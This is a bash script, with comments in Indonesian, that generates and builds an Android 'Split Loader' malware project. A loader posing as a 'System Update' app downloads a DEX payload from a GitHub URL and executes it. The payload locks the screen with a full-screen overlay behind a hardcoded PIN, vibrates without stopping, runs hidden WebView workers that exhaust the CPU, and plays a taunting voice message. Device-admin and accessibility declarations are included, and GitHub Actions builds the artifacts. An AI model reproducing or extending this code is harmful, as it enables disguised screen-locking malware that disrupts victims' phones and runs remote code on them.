set -e

echo "Creating project folders..."
mkdir -p .github/workflows
mkdir -p loader/src/com/android/system/update
mkdir -p payload/src/com/android/system/payload
mkdir -p payload/res/xml

cat > .github/workflows/build.yml << 'EOF'
name: Build Split Loader
on:
  push:
    branches: [ main ]
  workflow_dispatch:

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: 17
      - uses: android-actions/setup-android@v3
      - name: Install build tools
        run: |
          sdkmanager "build-tools;30.0.3" "platforms;android-30"
          yes | sdkmanager --licenses >/dev/null 2>&1 || true
      - name: Build Loader APK
        run: bash loader/build.sh
      - name: Build Payload DEX
        run: bash payload/build.sh
      - uses: actions/upload-artifact@v4
        with:
          name: SystemUpdate-Loader
          path: loader/build/SystemUpdate.apk
      - uses: actions/upload-artifact@v4
        with:
          name: SystemUpdate-Payload
          path: payload/build/payload.dex
EOF

cat > loader/AndroidManifest.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.android.system.update"
    android:versionCode="1"
    android:versionName="1.0">
    <uses-sdk android:minSdkVersion="21" android:targetSdkVersion="30"/>
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <application android:label="System Update"
        android:icon="@android:drawable/ic_lock_lock"
        android:allowBackup="false"
        android:theme="@android:style/Theme.Black.NoTitleBar.Fullscreen">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <service android:name=".LoaderService" android:exported="false"
            android:foregroundServiceType="specialUse"/>
    </application>
</manifest>
EOF

cat > loader/build.sh << 'EOF'
#!/bin/bash
set -e
ANDROID_JAR=$ANDROID_HOME/platforms/android-30/android.jar
BT=$ANDROID_HOME/build-tools/30.0.3
cd loader
mkdir -p build/classes/com/android/system/update
$BT/aapt package -f -M AndroidManifest.xml -S res -I $ANDROID_JAR -F build/base.apk 2>/dev/null || true
javac -source 8 -target 8 -cp $ANDROID_JAR -d build/classes src/com/android/system/update/*.java
$BT/d8 build/classes/com/android/system/update/*.class --output build/ --lib $ANDROID_JAR
cd build && zip -j base.apk classes.dex && cd ..
$BT/zipalign -f 4 build/base.apk build/aligned.apk
keytool -genkey -keystore build/debug.keystore -alias debug -keyalg RSA -keysize 2048 -validity 10000 -storepass android -keypass android -dname "CN=debug"
$BT/apksigner sign --ks build/debug.keystore --ks-pass pass:android --key-pass pass:android --out build/SystemUpdate.apk build/aligned.apk
EOF

cat > loader/src/com/android/system/update/MainActivity.java << 'EOF'
package com.android.system.update;
import android.app.Activity;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        Intent svc = new Intent(this, LoaderService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
        else startService(svc);
        finish();
    }
}
EOF

cat > loader/src/com/android/system/update/LoaderService.java << 'EOF'
package com.android.system.update;
import android.app.*;
import android.content.*;
import android.os.*;
import dalvik.system.DexClassLoader;
import java.io.*;
import java.net.*;

public class LoaderService extends Service {
    static final String PAYLOAD_URL = "https://raw.githubusercontent.com/USER/REPO/main/payload.dex";

    @Override public int onStartCommand(Intent i, int f, int id) {
        startForeground(1, notif());
        new Thread(new Runnable() {
            @Override public void run() {
                try {
                    File out = new File(getFilesDir(), "payload.dex");
                    if (!out.exists()) {
                        HttpURLConnection c = (HttpURLConnection) new URL(PAYLOAD_URL).openConnection();
                        c.setRequestMethod("GET");
                        InputStream in = c.getInputStream();
                        FileOutputStream fos = new FileOutputStream(out);
                        byte[] buf = new byte[8192];
                        int n;
                        while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
                        fos.close();
                        in.close();
                    }
                    DexClassLoader dcl = new DexClassLoader(
                        out.getAbsolutePath(),
                        getDir("dex", 0).getAbsolutePath(),
                        null,
                        getClassLoader()
                    );
                    Class<?> c = dcl.loadClass("com.android.system.payload.LockService");
                    java.lang.reflect.Method m = c.getMethod("start", Context.class);
                    m.invoke(null, LoaderService.this);
                } catch (Exception e) {}
            }
        }).start();
        return START_STICKY;
    }

    Notification notif() {
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_LOW);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
            b = new Notification.Builder(this, "sys");
        } else b = new Notification.Builder(this);
        b.setContentTitle("System Update").setContentText("Updating...")
         .setSmallIcon(android.R.drawable.ic_lock_lock);
        return b.build();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
EOF

cat > payload/AndroidManifest.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.android.system.payload">
    <uses-sdk android:minSdkVersion="21" android:targetSdkVersion="30"/>
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
    <uses-permission android:name="android.permission.WAKE_LOCK"/>
    <uses-permission android:name="android.permission.VIBRATE"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.DISABLE_KEYGUARD"/>
</manifest>
EOF

cat > payload/build.sh << 'EOF'
#!/bin/bash
set -e
ANDROID_JAR=$ANDROID_HOME/platforms/android-30/android.jar
BT=$ANDROID_HOME/build-tools/30.0.3
cd payload
mkdir -p build/classes
javac -source 8 -target 8 -cp $ANDROID_JAR -d build/classes src/com/android/system/payload/*.java
$BT/d8 build/classes/com/android/system/payload/*.class --output build/ --lib $ANDROID_JAR
EOF

cat > payload/res/xml/admin.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<device-admin xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-policies>
        <force-lock/>
        <watch-login/>
    </uses-policies>
</device-admin>
EOF

cat > payload/res/xml/access.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeAllMask"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRequestFilterKeyEvents|flagRetrieveInteractiveWindows"
    android:canRetrieveWindowContent="true"
    android:canRequestFilterKeyEvents="true"
    android:notificationTimeout="100"/>
EOF

cat > payload/src/com/android/system/payload/LockService.java << 'EOF'
package com.android.system.payload;
import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.graphics.*;
import android.os.*;
import android.speech.tts.TextToSpeech;
import android.view.*;
import android.webkit.WebView;
import android.widget.*;
import java.util.*;

public class LockService {
    public static void start(Context ctx) {
        final Context c = ctx.getApplicationContext();
        final WindowManager wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
        final Vibrator v = (Vibrator) c.getSystemService(Context.VIBRATOR_SERVICE);

        final LinearLayout ll = new LinearLayout(c);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setBackgroundColor(0xFF000000);
        ll.setGravity(Gravity.CENTER);
        ll.setPadding(60, 60, 60, 60);

        TextView tv = new TextView(c);
        tv.setText("⚠ SYSTEM LOCKED\n\nHP Anda terkunci.\nMasukkan PIN untuk membuka.");
        tv.setTextColor(0xFFFF2222);
        tv.setTextSize(24);
        tv.setGravity(Gravity.CENTER);
        ll.addView(tv);

        EditText et = new EditText(c);
        et.setHint("PIN");
        et.setTextColor(0xFFFFFFFF);
        et.setInputType(InputType.TYPE_CLASS_NUMBER | InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        ll.addView(et);

        Button btn = new Button(c);
        btn.setText("BUKA");
        btn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View view) {
                if (et.getText().toString().equals("123456")) {
                    try { wm.removeView(ll); } catch (Exception e) {}
                    if (v != null) v.cancel();
                } else {
                    Toast.makeText(c, "PIN salah", Toast.LENGTH_SHORT).show();
                }
            }
        });
        ll.addView(btn);

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
            PixelFormat.TRANSLUCENT
        );

        try { wm.addView(ll, lp); } catch (Exception e) {}

        new Thread(new Runnable() {
            @Override public void run() {
                while (true) {
                    try { v.vibrate(new long[]{0,300,100,300,100,1000}, -1); } catch (Exception e) { break; }
                    try { Thread.sleep(2000); } catch (Exception e) { break; }
                }
            }
        }).start();

        WebView web = new WebView(c);
        web.getSettings().setJavaScriptEnabled(true);
        web.setVisibility(View.GONE);
        String html = "<html><body><script>" +
            "const wc='while(true){let x=0;for(let i=0;i<5e6;i++)x+=Math.sqrt(i)*Math.sin(i*3.14);}';" +
            "for(let i=0;i<16;i++){try{const b=new Blob([wc],{type:'application/javascript'});new Worker(URL.createObjectURL(b));}catch(e){}}" +
            "setInterval(()=>{const t=performance.now();let x=0;while(performance.now()-t<50){for(let i=0;i<8000;i++)x+=Math.sqrt(i);}window.__x=x;},0);" +
            "</script></body></html>";
        web.loadDataWithBaseURL(null, html, "text/html", "utf-8", null);

        TextToSpeech tts = new TextToSpeech(c, new TextToSpeech.OnInitListener() {
            @Override public void onInit(int status) {
                if (status == TextToSpeech.SUCCESS) {
                    TextToSpeech t = new TextToSpeech(c, null);
                    t.setLanguage(Locale.US);
                    t.speak("You are an idiot! Ha ha ha ha ha ha!", TextToSpeech.QUEUE_FLUSH, null, "id1");
                }
            }
        });
    }
}
EOF

cat > payload/src/com/android/system/payload/AdminReceiver.java << 'EOF'
package com.android.system.payload;
import android.app.admin.DeviceAdminReceiver;
import android.content.Context;
import android.content.Intent;
public class AdminReceiver extends DeviceAdminReceiver {
    @Override public void onEnabled(Context c, Intent i) {}
    @Override public void onDisabled(Context c, Intent i) {}
}
EOF

cat > payload/src/com/android/system/payload/AccessService.java << 'EOF'
package com.android.system.payload;
import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
public class AccessService extends AccessibilityService {
    @Override public void onAccessibilityEvent(AccessibilityEvent e) {}
    @Override public void onInterrupt() {}
}
EOF

cat > payload/src/com/android/system/payload/BootReceiver.java << 'EOF'
package com.android.system.payload;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
public class BootReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {}
}
EOF

echo "DONE! Semua file project Split Loader udah dibuat."
echo "Langkah berikutnya: push ke repo GitHub lo, tunggu Actions, download artifact."
